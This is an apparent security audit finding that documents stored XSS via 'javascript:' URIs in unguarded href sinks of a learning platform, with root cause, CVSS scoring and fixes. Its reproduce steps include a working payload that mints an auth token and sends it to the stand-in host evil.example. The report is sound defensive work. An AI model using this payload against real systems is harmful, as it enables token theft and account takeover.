# VULN-002 — Stored XSS via `javascript:` URIs at user-controlled `href` sinks that skip `safeHref` → account takeover

- **Severity:** High (Sink 1) / Low (Sinks 2–3)
- **CVSS 3.1:** 8.3 — `AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N` (Sink 1)
- **Confidence:** 8/10 (click-triggered; React-19 `javascript:` href execution documented but not runtime-verified)
- **Raw finding:** F-34 (merges F-58's `avatar_image`/`details` sink note as a related self-service write vector)
- **Category:** Stored XSS (CWE-79) / improper URL scheme neutralization
- **Location (Sink 1):** `apps/web/app/orgs/[orgslug]/(withmenu)/user/[username]/UserProfileClient.tsx:213-219`
- **Status:** CONFIRMED (Sink 1, static) / LIKELY (Sinks 2–3). Runtime confirmation of `javascript:`-href click execution is NEEDS_MANUAL for stage 10.

## Description

The frontend ships a URL guard, `safeHref()` (`apps/web/services/security/url.ts:39-50`), whose contract is that `javascript:`, `data:`, `vbscript:` etc. collapse to `'#'`. It is applied consistently across most link renderers (`LandingBlocks.tsx`, `ButtonsExtension.tsx`). Three render sites bind an author/user-controlled URL **directly** to an `<a href>` without calling it.

**Sink 1 — user profile links (the important one, lowest privilege bar):**
```tsx
// UserProfileClient.tsx:213-219
<a key={linkIndex} href={link.url} target="_blank" rel="noopener noreferrer" …>
```
`link.url` comes from the user's own `profile` JSON. On the backend `profile` is a free-form dict on `User`/`UserUpdate` (`apps/api/src/db/users.py:22,50`), is **not** in `_PROTECTED_FIELDS` (`apps/api/src/services/users/users.py:572-579`), and is written verbatim by `update_user`'s setattr loop (`:591-593`). `_reject_urls_in_profile_fields` (`:542-546`) only scans the display-name fields (`username`/`first_name`/`last_name`) — it never inspects `profile.sections[].links[].url`. `UserReadPublic` intentionally exposes `profile` as public content (`db/users.py:84-97`), and the profile page renders it to any signed-in viewer.

React 19 renders a `javascript:` href (dev-time warning only, not blocked), and there is **no `script-src` CSP** anywhere (only `frame-ancestors`, `next.config.js:33-34`; nginx none — VULN-038), so a click on the link runs script in the LearnHouse origin. Because the access token is **JS-readable** (React state via `AuthContext.tsx:326-330`; and any script can `fetch('/api/auth/refresh',{credentials:'include'})` to mint a fresh 8h Bearer), the XSS escalates to full authenticated API access as the victim → account takeover.

**Sink 2 — custom landing buttons:** `apps/web/components/Landings/LandingCustom.tsx:147` (hero) and `:183` (text+image) render `href={button.link}`; the file does not even import `safeHref`. Source: org customization landing (admin/maintainer-set). Victim: unauthenticated public visitors. **Severity Low** — the required privilege (org admin/maintainer) already has arbitrary org-wide JS via `org.scripts` (see intended-behavior F-32), so this grants nothing new.

**Sink 3 — course "learnings" links:** `apps/web/app/orgs/[orgslug]/(withmenu)/course/[courseuuid]/course.tsx:526` renders `href={learning.link}` from author-set course data. Victim: learners/visitors. **Severity Low** — the course author already has the strictly-stronger auto-firing XSS of VULN-001.

Related sink set (from F-58): `update_user` also writes `avatar_image` (arbitrary string) and `details` (arbitrary dict) verbatim, so those fields are further unvalidated self-controlled content returned in `UserReadPublic` — same self-service write channel, frontend-renderer-dependent.

## Root cause

Three `<a href>` (and the `avatar_image`/`details`) render/return sites bind attacker-controlled URL/content fields without the existing `safeHref()` scheme guard, and the backend `update_user` path does not validate `profile.links[].url` (or `avatar_image`) scheme — `profile` is outside both `_PROTECTED_FIELDS` and `_reject_urls_in_profile_fields`.

## Reproduce steps

1. As any registered user, update your own profile:
   ```http
   PUT /api/v1/users/{own_user_uuid}
   Cookie: LH_access=<your JWT>
   Content-Type: application/json

   {"profile":{"sections":[{"type":"links","links":[
     {"title":"My site","url":"javascript:(async()=>{const j=await (await fetch('/api/auth/refresh',{credentials:'include'})).json();new Image().src='https://evil.example/t?d='+encodeURIComponent(JSON.stringify(j))})()"}
   ]}]}}
   ```
2. Send an admin/instructor your public profile URL `/orgs/{slug}/user/{yourusername}` (viewing requires a session).
3. When they click the profile link, script runs as them in the LearnHouse origin; the exfiltrated token is replayed against `/api/v1/*`.

## Exploitation scenario

- **Role to plant (Sink 1):** any registered user (role 4) editing their own profile — the lowest privilege tier on the platform.
- **Victim:** any authenticated viewer who clicks the link, including instructors, org-admins, and member-superadmins.
- **Gain:** same-origin execution → JS-readable access-token theft → account takeover of a higher-privileged viewer. This is the *novel* expansion over VULN-001 (course-author) and F-32 (org-admin): stored XSS reaching an admin now starts from a self-service account.

## Impact assessment

Sink 1 lets the lowest-privilege account stage a click-triggered stored XSS against admins → ATO, then chain into VULN-003/VULN-007 for org control. Sinks 2–3 are defense-in-depth regressions at privilege tiers that already hold stronger XSS. Requires the victim to click (UI:R) — lower practical hit-rate than VULN-001's auto-firing `onerror`, but the reachable-admin angle makes it High.

## Suggested fix

Wrap all three sinks in `safeHref(...)` (mirroring `LandingBlocks.tsx`): `<a href={safeHref(link.url)} …>`. Additionally validate `profile.links[].url` (and `avatar_image`) scheme server-side in `update_user` (allow only `http`/`https`/`mailto`), and add `profile`/`avatar_image` URL scanning to `_reject_urls_in_profile_fields`. Add a CSP `script-src 'self'` at the edge and move the client token out of JS-readable storage.
